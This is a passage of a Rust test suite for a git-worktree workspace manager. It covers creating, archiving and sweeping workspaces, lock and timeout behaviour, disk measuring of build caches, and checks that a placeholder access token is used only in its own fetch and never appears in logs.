    move_repo(&setup, old.project, new.to_str().unwrap());

    let id = setup.create(&old, "main", "after").await;
    assert_eq!(
        readme(&setup.workspaces.worktree(id).await.unwrap()),
        "new\n"
    );
    // The old repo's branch is gone from the clone.
    let err = setup
        .workspaces
        .create(old.project, "only-old", "stale")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::UnknownBase(b) if b == "only-old"),
        "{err}"
    );
}

const TOKEN: &str = "ghp_testtokenvalue0123456789abcdef";

fn secrets_with_token() -> Arc<MemorySecrets> {
    let secrets = Arc::new(MemorySecrets::default());
    secrets.set("github:rawphp", TOKEN).unwrap();
    secrets
}

/// Settings with `project`'s repo at `repo`.
fn move_repo(setup: &Setup, project: ProjectId, repo: &str) {
    let mut store = setup.store.lock().unwrap();
    let mut settings = store.settings().unwrap();
    settings.seq += 1;
    settings
        .projects
        .iter_mut()
        .find(|p| p.id == project)
        .unwrap()
        .repo = repo.to_owned();
    assert!(store.apply_settings(settings).unwrap());
}

#[tokio::test]
async fn only_the_token_fetch_in_the_fetch_repo_carries_the_token() {
    let setup = Setup::with_git_log(Some(secrets_with_token()));
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on(remote.project, "rawphp");
    let id = setup
        .make(
            &remote,
            "run",
            new_branch("main", "fac/3-1"),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();
    setup.workspaces.archive(id, false).await.unwrap();

    let data = std::fs::canonicalize(setup.data.path()).unwrap();
    let calls = setup.git_calls();
    let with: Vec<_> = calls.iter().filter(|(token, ..)| *token).collect();
    assert_eq!(with.len(), 1, "{calls:#?}");
    let (_, dir, args, git_dir, common) = with[0];
    let fetch_repo = data.join("fetches").join(format!("{}.git", remote.project));
    assert_eq!(dir, &fetch_repo);
    // The call is pinned to the fetch repo, so no discovery can lead it to another. The variables
    // hold the path as the daemon spelled it, which on macOS is `/tmp` for what `pwd` resolves to
    // `/private/tmp`; the repo is gone by now, so its folder is resolved through its parent.
    let resolved = |path: &str| {
        let path = Path::new(path);
        std::fs::canonicalize(path.parent().unwrap())
            .unwrap()
            .join(path.file_name().unwrap())
    };
    assert_eq!(resolved(git_dir), fetch_repo);
    assert_eq!(resolved(common), fetch_repo);
    assert!(args.contains(" fetch --quiet "), "{args}");
    assert!(!args.contains(TOKEN), "{args}");
    // Every call in the shared clone or a worktree has none, and there were some.
    let shared: Vec<_> = calls
        .iter()
        .filter(|(_, dir, ..)| {
            dir.starts_with(data.join("clones")) || dir.starts_with(data.join("worktrees"))
        })
        .collect();
    assert!(shared.len() > 3, "{calls:#?}");
    assert!(shared.iter().all(|(token, ..)| !token), "{shared:#?}");
}

#[tokio::test]
async fn a_project_whose_factory_is_off_but_has_a_login_works_as_before_and_no_call_has_the_token()
{
    // No secret store at all: the factory is off, so no token is wanted.
    let setup = Setup::with_git_log(None);
    let remote = setup.project(&[("README.md", "hello\n")]);
    {
        let mut store = setup.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        settings.project_factory.insert(
            remote.project,
            ProjectFactory {
                on: false,
                logins: vec!["rawphp".into()],
                paused: false,
                ..Default::default()
            },
        );
        assert!(store.apply_settings(settings).unwrap());
    }

    let id = setup.create(&remote, "main", "run").await;

    assert!(
        setup
            .workspaces
            .worktree(id)
            .await
            .unwrap()
            .join("README.md")
            .exists()
    );
    assert!(!setup.data.path().join("fetches").exists());
    let calls = setup.git_calls();
    assert!(!calls.is_empty());
    assert!(calls.iter().all(|(token, ..)| !token), "{calls:#?}");
}

#[tokio::test]
async fn a_token_fetch_that_fails_never_shows_the_token() {
    let logs = Logged::everywhere();
    let setup = Setup::with_secrets(secrets_with_token());
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.factory_on(remote.project, "rawphp");
    move_repo(&setup, remote.project, "/no/such/place/repo.git");

    let err = setup
        .workspaces
        .create(remote.project, "main", "run")
        .await
        .unwrap_err();

    assert!(
        matches!(
            &err,
            WorkspaceError::Git {
                command: "fetch",
                ..
            }
        ),
        "{err}"
    );
    assert!(!err.to_string().contains(TOKEN), "{err}");
    assert!(!format!("{err:?}").contains(TOKEN), "{err:?}");
    assert!(!logs.text().contains(TOKEN));
    assert!(setup.workspace_records().is_empty());
    assert!(
        !setup
            .data
            .path()
            .join("fetches")
            .join(format!("{}.git", remote.project))
            .exists()
    );
}

#[tokio::test]
async fn two_creates_of_one_tag_and_name_at_once_make_one_workspace() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let make = || {
        setup.make(
            &remote,
            "run",
            new_branch("main", "fac/4-1"),
            commands(&["true"], 30),
            tag(remote.project, "run"),
        )
    };

    let (a, b) = tokio::join!(make(), make());

    let (a, b) = (a.unwrap(), b.unwrap());
    assert_eq!(a, b);
    assert_eq!(setup.workspace_records().len(), 1);
    let mut want = vec![a.to_string(), format!("{a}.factory")];
    want.sort();
    assert_eq!(setup.folders(remote.project), want);
    assert_eq!(setup.terminals_of(a).len(), 1);
}

#[tokio::test]
async fn a_folder_a_p1_workspace_left_makes_a_new_branch_of_its_name_fail_and_stays() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let legacy = setup.legacy(remote.project, "old-work");
    std::fs::create_dir_all(&legacy).unwrap();
    std::fs::write(legacy.join("notes.txt"), "mine\n").unwrap();

    let err = setup
        .make(
            &remote,
            "again",
            new_branch("main", "old-work"),
            Provision::Own,
            None,
        )
        .await
        .unwrap_err();

    assert!(
        matches!(&err, WorkspaceError::BranchExists(b) if b == "old-work"),
        "{err}"
    );
    assert_eq!(
        std::fs::read_to_string(legacy.join("notes.txt")).unwrap(),
        "mine\n"
    );
    assert_eq!(setup.folders(remote.project), ["old-work"]);
    assert!(setup.workspace_records().is_empty());
}

#[tokio::test]
async fn a_command_that_ended_in_time_leaves_no_watcher_behind() {
    let limit = Setup::marker(3187);
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup
        .make(
            &remote,
            "quick",
            new_branch("main", "quick"),
            commands(&["true"], limit),
            None,
        )
        .await
        .unwrap();

    let terminal = setup.setup_ended(id).await;
    assert_eq!(terminal.exit_code, Some(0));
    // The watcher is stopped as the terminal ends; the kill is asynchronous.
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        let left = Setup::processes_with(&format!("sleep {limit}"));
        if left.is_empty() {
            break;
        }
        assert!(Instant::now() < deadline, "left running: {left:?}");
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
}

#[tokio::test]
async fn the_watcher_of_a_command_that_ended_in_time_is_stopped_before_the_next_command_runs() {
    let limit = Setup::marker(3189);
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup
        .make(
            &remote,
            "next",
            new_branch("main", "next"),
            commands(&["true", "sleep 6"], limit),
            None,
        )
        .await
        .unwrap();

    // The terminal's hangup ends any process left behind once the last command ends, so a
    // first command's watcher that outlived it shows only while a later one still runs.
    let deadline = Instant::now() + WAIT;
    let terminal = loop {
        let terminals = setup.terminals_of(id);
        if let [terminal] = terminals.as_slice()
            && setup.screen(terminal.body.id).await.contains("$ sleep 6")
        {
            break terminal.body.id;
        }
        assert!(
            Instant::now() < deadline,
            "the second command never started"
        );
        tokio::time::sleep(Duration::from_millis(50)).await;
    };
    // The first watcher is stopped before the second command is printed; its sleep may take a
    // moment to be reaped.
    let deadline = Instant::now() + Duration::from_secs(3);
    loop {
        let watchers = Setup::processes_with(&format!("sleep {limit}"));
        if watchers.len() == 1 {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "one watcher, the second command's, should run: {watchers:?}"
        );
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    setup.terminals.close(terminal).await.unwrap();
}

#[tokio::test]
async fn an_empty_list_of_commands_is_no_setup() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup
        .make(
            &remote,
            "none",
            new_branch("main", "none"),
            commands(&[], 30),
            None,
        )
        .await
        .unwrap();
    assert_eq!(setup.body(id).setup, None);
    assert!(setup.terminals_of(id).is_empty());
}

#[tokio::test]
async fn a_failed_tagged_create_takes_its_marker_back() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let first = setup.create(&remote, "main", "first").await;

    // The store refuses every write, so the create fails after its marker is written.
    setup.store.lock().unwrap().refuse_writes(true);
    let err = setup
        .make(
            &remote,
            "second",
            new_branch("main", "fac/5-2"),
            Provision::Own,
            tag(remote.project, "run"),
        )
        .await;
    setup.store.lock().unwrap().refuse_writes(false);

    assert!(matches!(err, Err(WorkspaceError::Store(_))), "{err:?}");
    assert_eq!(setup.folders(remote.project), [first.to_string()]);
}

#[tokio::test]
async fn a_folder_of_worktrees_that_cannot_be_read_fails_a_tagged_create() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    // Not a folder: what lists no marker is no reason to make a second workspace.
    let worktrees = setup.data.path().join("worktrees");
    std::fs::create_dir_all(&worktrees).unwrap();
    std::fs::write(worktrees.join(remote.project.to_string()), "").unwrap();

    let err = setup
        .make(
            &remote,
            "a",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap_err();

    assert!(matches!(err, WorkspaceError::Io(_)), "{err:?}");
    assert!(setup.workspace_records().is_empty());
}

/// Writes `shot.png` into the folder it is given, as the files route does.
fn write_shot(folder: &Path) -> io::Result<PathBuf> {
    std::fs::create_dir_all(folder)?;
    std::fs::write(folder.join("shot.png"), b"png")?;
    Ok(folder.join("shot.png"))
}

#[tokio::test]
async fn a_file_kept_for_a_live_workspace_lands_in_its_files_folder_outside_the_worktree() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "shots").await;
    let worktree = setup.worktree(remote.project, "shots");

    let kept = setup.workspaces.keep_file(id, blocking(write_shot)).await;
    let path = kept.unwrap().unwrap();

    assert_eq!(
        path,
        setup
            .data
            .path()
            .join("files")
            .join(id.to_string())
            .join("shot.png")
    );
    assert_eq!(std::fs::read(&path).unwrap(), b"png");
    assert!(!path.starts_with(&worktree));
    assert_eq!(git(&worktree, &["status", "--porcelain"]), "");
}

#[tokio::test]
async fn a_file_kept_for_an_unknown_workspace_is_unknown_and_makes_no_folder() {
    let setup = Setup::new();
    let id = WorkspaceId::random();
    let kept = setup.workspaces.keep_file(id, blocking(write_shot)).await;
    assert!(matches!(kept, Err(WorkspaceError::Unknown(gone)) if gone == id));
    assert!(
        !setup
            .data
            .path()
            .join("files")
            .join(id.to_string())
            .exists()
    );
}

#[tokio::test]
async fn an_archive_removes_the_files_folder_and_a_file_kept_after_it_is_unknown() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "shots").await;
    let path = setup
        .workspaces
        .keep_file(id, blocking(write_shot))
        .await
        .unwrap()
        .unwrap();
    let folder = path.parent().unwrap().to_path_buf();
    assert!(folder.exists());

    setup.workspaces.archive(id, false).await.unwrap();
    assert!(!folder.exists(), "the archive removes the files folder");

    let kept = setup.workspaces.keep_file(id, blocking(write_shot)).await;
    assert!(matches!(kept, Err(WorkspaceError::Unknown(gone)) if gone == id));
    assert!(
        !folder.exists(),
        "an archived workspace's folder is not made again"
    );
}

#[tokio::test]
async fn an_archive_with_no_files_folder_still_succeeds() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "plain").await;
    setup.workspaces.archive(id, false).await.unwrap();
    assert!(setup.record(id).unwrap().deleted);
}

#[tokio::test]
async fn sweep_removes_the_files_folder_an_archive_left_and_keeps_a_live_workspaces() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let live = setup.create(&remote, "main", "live").await;
    let archived = setup.create(&remote, "main", "archived").await;
    let folders: Vec<PathBuf> = [live, archived]
        .into_iter()
        .map(|id| {
            let folder = setup.data.path().join("files").join(id.to_string());
            std::fs::create_dir_all(&folder).unwrap();
            std::fs::write(folder.join("shot.png"), b"png").unwrap();
            folder
        })
        .collect();
    // An archive that was interrupted: the record says archived, the files folder is still there.
    let body = setup.body(archived);
    setup.workspaces.inner.write(body, true).await.unwrap();
    // A folder whose workspace has no record, and one that names no workspace.
    let gone = setup
        .data
        .path()
        .join("files")
        .join(WorkspaceId::random().to_string());
    std::fs::create_dir_all(&gone).unwrap();
    let stray = setup.data.path().join("files").join("notes");
    std::fs::create_dir_all(&stray).unwrap();
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    emptied(&folders[1]).await;
    assert!(!folders[1].exists(), "an archived workspace's");
    assert!(folders[0].join("shot.png").exists(), "a live workspace's");
    assert!(gone.exists(), "a workspace with no record is left");
    assert!(stray.exists(), "a folder that is no workspace's is left");
    assert!(logs.text().contains("notes"), "{}", logs.text());
}

/// A store made again over the same data directory holds no workspace records: a files folder
/// is then not known to be an archived workspace's, so it is kept.
#[tokio::test]
async fn sweep_over_a_fresh_store_keeps_a_live_workspaces_files() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "live").await;
    let kept = setup
        .workspaces
        .keep_file(id, blocking(write_shot))
        .await
        .unwrap()
        .unwrap();
    let fresh = Arc::new(Mutex::new(
        Store::open(setup.data.path().join("fresh.db")).unwrap(),
    ));

    setup.workspaces_as(setup.me, fresh).sweep().await.unwrap();

    assert!(kept.exists(), "{}", kept.display());
}

#[tokio::test]
async fn sweep_with_no_files_folder_is_fine() {
    let setup = Setup::new();
    assert!(!setup.data.path().join("files").exists());
    setup.workspaces.sweep().await.unwrap();
}

#[tokio::test]
async fn a_write_for_a_workspace_holds_its_lifecycle_lock_until_it_ends() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "held").await;
    let (release, released) = std::sync::mpsc::channel::<()>();
    let (writing, written) = tokio::sync::oneshot::channel::<()>();
    let caller = {
        let workspaces = Workspaces {
            inner: setup.workspaces.inner.clone(),
        };
        tokio::spawn(async move {
            workspaces
                .keep_file(
                    id,
                    blocking(move |folder| {
                        let path = write_shot(folder)?;
                        let _ = writing.send(());
                        let _ = released.recv();
                        Ok(path)
                    }),
                )
                .await
        })
    };
    tokio::time::timeout(WAIT, written)
        .await
        .expect("the write runs in time")
        .expect("the write runs");
    caller.abort();
    let _ = caller.await;
    let folder = setup.data.path().join("files").join(id.to_string());
    assert!(folder.join("shot.png").exists());

    let archive = setup.workspaces.archive(id, false);
    tokio::pin!(archive);
    assert!(
        tokio::time::timeout(Duration::from_millis(500), &mut archive)
            .await
            .is_err(),
        "the archive ran while a write still held the workspace"
    );
    release.send(()).unwrap();
    tokio::time::timeout(WAIT, archive)
        .await
        .expect("the archive runs once the write ends")
        .unwrap();
    assert!(!folder.exists(), "the folder goes with what was written");
}

#[tokio::test]
async fn an_archive_refused_as_dirty_keeps_the_files_folder() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "dirty").await;
    let path = setup
        .workspaces
        .keep_file(id, blocking(write_shot))
        .await
        .unwrap()
        .unwrap();
    let worktree = setup.worktree(remote.project, "dirty");
    std::fs::write(worktree.join("notes.txt"), "work\n").unwrap();

    let refused = setup.workspaces.archive(id, false).await;
    assert!(
        matches!(refused, Err(WorkspaceError::Dirty(_))),
        "{refused:?}"
    );
    assert!(path.exists(), "a refused archive keeps the files");
    assert!(!setup.record(id).unwrap().deleted);
}

mod checkout_workers {
    use super::*;

    fn made_by_each_plan(setup: &Setup, remote: &Remote) -> [(&'static str, Checkout); 3] {
        remote.push("feature", &[("FEATURE.md", "feature\n")]);
        let sha = setup.remote_at(remote, "main");
        [
            ("new", new_branch("main", "new")),
            ("existing", existing("feature")),
            ("detached", commit_of(&sha)),
        ]
    }

    #[tokio::test]
    async fn each_plans_worktree_add_checks_out_with_one_worker_per_core() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);

        for (name, checkout) in made_by_each_plan(&setup, &remote) {
            let id = setup
                .make(&remote, name, checkout, Provision::None, None)
                .await
                .unwrap();
            assert!(
                setup
                    .folder_of(remote.project, id)
                    .join("README.md")
                    .exists(),
                "{name}"
            );
        }

        let adds: Vec<String> = setup
            .git_calls()
            .into_iter()
            .map(|(_, _, args, ..)| args)
            .filter(|args| args.contains("worktree add "))
            .collect();
        assert_eq!(adds.len(), 3, "{adds:#?}");
        assert!(
            adds.iter()
                .all(|args| args.starts_with("-c checkout.workers=0 worktree add ")),
            "{adds:#?}"
        );
    }

    #[tokio::test]
    async fn no_other_git_call_a_create_makes_carries_the_setting() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);

        for (name, checkout) in made_by_each_plan(&setup, &remote) {
            setup
                .make(&remote, name, checkout, Provision::None, None)
                .await
                .unwrap();
        }

        let calls = setup.git_calls();
        let others: Vec<&String> = calls
            .iter()
            .map(|(_, _, args, ..)| args)
            .filter(|args| !args.contains("worktree add "))
            .collect();
        assert!(!others.is_empty());
        assert!(
            others.iter().all(|args| !args.contains("checkout.workers")),
            "{others:#?}"
        );
    }

    #[tokio::test]
    async fn a_worktree_add_git_refuses_is_still_reported_as_a_worktree_failure_for_each_plan() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("README.md", "hello\n")]);
        let plans = made_by_each_plan(&setup, &remote);
        let wrapper = setup.data.path().join("git-wrapper.sh");
        let script = std::fs::read_to_string(&wrapper).unwrap().replacen(
            "#!/bin/sh\n",
            "#!/bin/sh\ncase \" $* \" in *\" worktree add \"*) echo 'fatal: refused' >&2; exit 128;; esac\n",
            1,
        );
        std::fs::write(&wrapper, script).unwrap();

        for (name, checkout) in plans {
            let err = setup
                .make(&remote, name, checkout, Provision::None, None)
                .await
                .unwrap_err();

            assert!(
                matches!(
                    &err,
                    WorkspaceError::Git { command: "worktree", stderr } if stderr == "fatal: refused"
                ),
                "{name}: {err}"
            );
        }
        assert!(setup.folders(remote.project).is_empty());
    }
}

mod disk_measuring {
    use super::*;
    use crate::workspaces::{LiveWorktree, Unclaimed};

    const CACHE_TAG: &str = "Signature: 8a477f597d28d172789f06886806bc55\n";
    const IGNORES: &str = "target/\nnode_modules/\nplain/\n.cached/\n.venv/\n.DS_Store\n";

    fn started() -> (Setup, Remote) {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n"), (".gitignore", IGNORES)]);
        (setup, remote)
    }

    fn write(path: PathBuf, text: &str) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    fn names(found: &[Unclaimed]) -> Vec<&str> {
        found.iter().map(|entry| entry.name.as_str()).collect()
    }

    #[tokio::test]
    async fn build_files_are_the_ignored_folders_that_are_caches_or_made_again_at_any_depth() {
        let (setup, remote) = started();
        let id = setup.create(&remote, "main", "one").await;
        let worktree = setup.workspaces.worktree(id).await.unwrap();
        write(worktree.join("target/debug/a"), "a");
        write(worktree.join("web/app/node_modules/b"), "b");
        write(worktree.join("deep/.cached/CACHEDIR.TAG"), CACHE_TAG);
        write(worktree.join("plain/kept"), "kept");
        write(worktree.join(".venv/pyvenv.cfg"), "home = /usr/bin");
        write(worktree.join(".venv/CACHEDIR.TAG"), CACHE_TAG);
        write(worktree.join("web/.DS_Store"), "finder");

        let found = setup.workspaces.on_disk().await.unwrap();
        assert_eq!(
            found.workspaces,
            [LiveWorktree {
                id,
                build_files: vec![
                    worktree.join("deep/.cached/"),
                    worktree.join("target/"),
                    worktree.join("web/app/node_modules/"),
                ],
                folder: worktree,
            }]
        );
        assert_eq!(names(&found.unclaimed), Vec::<&str>::new());
    }

    #[tokio::test]
    async fn a_worktree_git_cannot_answer_for_has_no_build_files() {
        let (setup, remote) = started();
        let id = setup.create(&remote, "main", "one").await;
        let worktree = setup.workspaces.worktree(id).await.unwrap();
        write(worktree.join("target/debug/a"), "a");
        std::fs::write(worktree.join(".git"), "gitdir: /nowhere\n").unwrap();

        let found = setup.workspaces.on_disk().await.unwrap();
        assert_eq!(
            found.workspaces,
            [LiveWorktree {
                id,
                folder: worktree,
                build_files: Vec::new(),
            }]
        );
    }

    #[tokio::test]
    async fn a_folder_named_for_a_live_branch_and_a_marker_are_claimed_and_the_rest_are_not() {
        let (setup, remote) = started();
        let (id, worktree) = setup.p1_workspace(&remote, "fix-login").await;
        let gone = setup.create(&remote, "main", "gone").await;
        let left = setup.workspaces.worktree(gone).await.unwrap();
        {
            let mut record = setup.record(gone).unwrap();
            record.deleted = true;
            record.version += 100;
            let mut store = setup.store.lock().unwrap();
            store
                .apply(&AnyRecord::Workspace(record), setup.me)
                .unwrap();
        }
        let project = remote.project;
        let worktrees = setup.data.path().join("worktrees");
        let folder = worktrees.join(project.to_string());
        write(folder.join(format!("{gone}.factory")), "{}");
        write(folder.join("notes.txt"), "a file");
        write(worktrees.join("scratch/a"), "a");
        let upper_case = "ABCDEF00-0000-4000-8000-000000000000";
        write(worktrees.join(upper_case).join("a"), "a");

        let found = setup.workspaces.on_disk().await.unwrap();
        let live: Vec<_> = found.workspaces.iter().map(|w| (w.id, &w.folder)).collect();
        assert_eq!(live, [(id, &worktree)]);
        let mut unclaimed = names(&found.unclaimed);
        unclaimed.sort();
        let mut expected = vec![
            format!("{project}/{gone}"),
            format!("{project}/notes.txt"),
            upper_case.to_owned(),
            "scratch".to_owned(),
        ];
        expected.sort();
        assert_eq!(unclaimed, expected);
        assert!(found.unclaimed.iter().any(|entry| entry.path == left));
    }

    #[tokio::test]
    async fn a_worktree_that_has_a_live_workspaces_branch_is_claimed_under_any_folder_name() {
        let (setup, remote) = started();
        let (_, worktree) = setup.p1_workspace(&remote, "fix-login").await;
        let moved = worktree.with_file_name("elsewhere");
        let clone = setup.clone_of(remote.project);
        git(
            &clone,
            &[
                "worktree",
                "move",
                worktree.to_str().unwrap(),
                moved.to_str().unwrap(),
            ],
        );
        let found = setup.workspaces.on_disk().await.unwrap();
        assert_eq!(names(&found.unclaimed), Vec::<&str>::new());

        git(&moved, &["checkout", "-q", "--detach"]);
        let found = setup.workspaces.on_disk().await.unwrap();
        assert_eq!(
            names(&found.unclaimed),
            [format!("{}/elsewhere", remote.project)]
        );
    }

    #[tokio::test]
    async fn another_machines_live_workspace_claims_its_folder() {
        let (setup, remote) = started();
        let mine = setup.create(&remote, "main", "mine").await;
        let mut record = setup.record(mine).unwrap();
        record.owner = MachineId::random();
        record.body.id = WorkspaceId::random();
        record.body.branch = "theirs".into();
        let theirs = record.body.id;
        write(setup.folder_of(remote.project, theirs).join("a"), "a");
        let from = record.owner;
        setup
            .store
            .lock()
            .unwrap()
            .apply(&AnyRecord::Workspace(record), from)
            .unwrap();

        let found = setup.workspaces.on_disk().await.unwrap();
        let live: Vec<_> = found.workspaces.iter().map(|w| w.id).collect();
        assert_eq!(live, [mine, theirs]);
        assert_eq!(names(&found.unclaimed), Vec::<&str>::new());
    }

    #[tokio::test]
    async fn a_folder_being_made_under_its_projects_lock_is_not_seen_before_its_record() {
        let (setup, remote) = started();
        let folder = setup.folder_of(remote.project, WorkspaceId::random());
        let lock = setup.workspaces.inner.lock(remote.project);
        let held = lock.lock().await;
        write(folder.join("a"), "a");

        let mut listing = Box::pin(setup.workspaces.on_disk());
        assert!(
            tokio::time::timeout(Duration::from_millis(200), &mut listing)
                .await
                .is_err()
        );
        std::fs::remove_dir_all(&folder).unwrap();
        drop(held);
        assert_eq!(names(&listing.await.unwrap().unclaimed), Vec::<&str>::new());
    }

    #[tokio::test]
    async fn two_live_records_that_lead_to_one_folder_give_one_entry_and_this_machines_wins() {
        let (setup, remote) = started();
        let (mine, worktree) = setup.p1_workspace(&remote, "fix-login").await;
        let mut record = setup.record(mine).unwrap();
        record.version += 100;
        let mut theirs = record.clone();
        theirs.owner = MachineId::random();
        theirs.body.id = WorkspaceId::random();
        theirs.version = 1;
        let first = theirs.body.id;
        for record in [record, theirs] {
            let from = record.owner;
            let mut store = setup.store.lock().unwrap();
            store.apply(&AnyRecord::Workspace(record), from).unwrap();
        }
        let held = setup.store.lock().unwrap().live_workspaces().unwrap();
        let held: Vec<_> = held.iter().map(|record| record.body.id).collect();
        assert_eq!(held, [first, mine]);

        let found = setup.workspaces.on_disk().await.unwrap();
        let live: Vec<_> = found.workspaces.iter().map(|w| (w.id, &w.folder)).collect();
        assert_eq!(live, [(mine, &worktree)]);
    }

    #[tokio::test]
    async fn a_clone_git_cannot_list_fails_the_plan_and_a_missing_one_does_not() {
        let (setup, remote) = started();
        let id = setup.create(&remote, "main", "one").await;
        let clone = setup.clone_of(remote.project);
        std::fs::remove_file(clone.join("HEAD")).unwrap();
        let failed = setup.workspaces.on_disk().await;
        assert!(
            matches!(failed, Err(WorkspaceError::Git { .. })),
            "{failed:?}"
        );

        std::fs::remove_dir_all(&clone).unwrap();
        let found = setup.workspaces.on_disk().await.unwrap();
        let live: Vec<_> = found.workspaces.iter().map(|w| w.id).collect();
        assert_eq!(live, [id]);
        assert_eq!(names(&found.unclaimed), Vec::<&str>::new());
    }

    #[tokio::test]
    async fn a_folder_the_plan_cannot_list_fails_it() {
        let setup = Setup::new();
        let worktrees = setup.data.path().join("worktrees");
        let looped = |path: &Path| std::os::unix::fs::symlink(path, path).unwrap();

        let project = worktrees.join(ProjectId::random().to_string());
        std::fs::create_dir_all(&worktrees).unwrap();
        looped(&project);
        let failed = setup.workspaces.on_disk().await;
        assert!(matches!(failed, Err(WorkspaceError::Io(_))), "{failed:?}");

        std::fs::remove_file(&project).unwrap();
        std::fs::remove_dir(&worktrees).unwrap();
        looped(&worktrees);
        let failed = setup.workspaces.on_disk().await;
        assert!(matches!(failed, Err(WorkspaceError::Io(_))), "{failed:?}");
    }

    #[tokio::test]
    async fn a_folder_that_cannot_be_looked_at_is_an_error_and_a_missing_one_is_not() {
        use crate::workspaces::storage::is_folder;
        let dir = tempfile::tempdir().unwrap();
        let looped = dir.path().join("looped");
        std::os::unix::fs::symlink(&looped, &looped).unwrap();
        assert!(is_folder(dir.path()).await.unwrap());
        assert!(!is_folder(&looped).await.unwrap());
        assert!(!is_folder(&dir.path().join("missing")).await.unwrap());
        assert!(is_folder(&looped.join("inside")).await.is_err());
    }

    #[tokio::test]
    async fn a_shut_folder_and_a_file_in_a_projects_place_do_not_fail_the_plan() {
        use std::os::unix::fs::PermissionsExt as _;
        let (setup, remote) = started();
        setup.create(&remote, "main", "one").await;
        let worktrees = setup.data.path().join("worktrees");
        write(worktrees.join(ProjectId::random().to_string()), "a file");
        let shut = worktrees.join(remote.project.to_string());
        let mode = |mode| {
            std::fs::set_permissions(&shut, std::fs::Permissions::from_mode(mode)).unwrap();
        };
        mode(0o000);
        let found = setup.workspaces.on_disk().await;
        mode(0o700);
        assert_eq!(found.unwrap(), crate::workspaces::OnDisk::default());
    }

    #[tokio::test]
    async fn a_shut_clone_and_a_file_in_its_place_do_not_fail_the_plan() {
        use std::os::unix::fs::PermissionsExt as _;
        let (setup, remote) = started();
        let id = setup.create(&remote, "main", "one").await;
        let folder = setup.folder_of(remote.project, id);
        write(folder.with_file_name("left").join("a"), "a");
        let clone = setup.clone_of(remote.project);
        let clones = clone.parent().unwrap();
        let assert_planned = |place: &Path, found: Result<_, WorkspaceError>| {
            let found: crate::workspaces::OnDisk =
                found.unwrap_or_else(|error| panic!("{}: {error}", place.display()));
            let live: Vec<_> = found.workspaces.iter().map(|w| (w.id, &w.folder)).collect();
            assert_eq!(live, [(id, &folder)]);
            assert_eq!(
                names(&found.unclaimed),
                [format!("{}/left", remote.project)]
            );
        };
        for place in [&clone, clones] {
            let mode = |mode| {
                std::fs::set_permissions(place, std::fs::Permissions::from_mode(mode)).unwrap();
            };
            mode(0o000);
            let found = setup.workspaces.on_disk().await;
            mode(0o700);
            assert_planned(place, found);

            std::fs::remove_dir_all(place).unwrap();
            std::fs::write(place, "a file").unwrap();
            assert_planned(place, setup.workspaces.on_disk().await);
        }
    }

    #[tokio::test]
    async fn a_clone_that_cannot_be_looked_at_for_another_reason_fails_the_plan() {
        let (setup, remote) = started();
        setup.create(&remote, "main", "one").await;
        let clone = setup.clone_of(remote.project);
        std::fs::remove_dir_all(&clone).unwrap();
        std::os::unix::fs::symlink(&clone, &clone).unwrap();
        let failed = setup.workspaces.on_disk().await;
        assert!(matches!(failed, Err(WorkspaceError::Io(_))), "{failed:?}");
    }

    #[tokio::test]
    async fn a_machine_with_no_worktrees_has_nothing_on_disk() {
        let setup = Setup::new();
        assert_eq!(
            setup.workspaces.on_disk().await.unwrap(),
            crate::workspaces::OnDisk::default()
        );
    }
}

mod tidy_workspaces {
    use super::*;
    use crate::clock::FakeClock;
    use crate::workspaces::tidy::{
        ArchiveRefusals, BUILD_QUIET_FOR, MERGED_QUIET_FOR, QuietArchive, Running, Tidy,
    };

    pub(super) const CACHE_TAG: &str = "Signature: 8a477f597d28d172789f06886806bc55\n";

    #[derive(Default)]
    struct Sessions {
        factory: Mutex<Vec<SessionId>>,
        at_work: Mutex<Vec<SessionId>>,
    }

    impl Running for Sessions {
        fn factory_sessions(&self) -> Vec<SessionId> {
            self.factory.lock().unwrap().clone()
        }

        fn at_rest(&self, session: SessionId) -> bool {
            !self.at_work.lock().unwrap().contains(&session)
        }

        fn expire_settled(&self) -> futures::future::BoxFuture<'_, ()> {
            Box::pin(async {})
        }
    }

    pub(super) struct Tidying {
        pub(super) setup: Setup,
        remote: Remote,
        pub(super) clock: Arc<FakeClock>,
        sessions: Arc<Sessions>,
    }

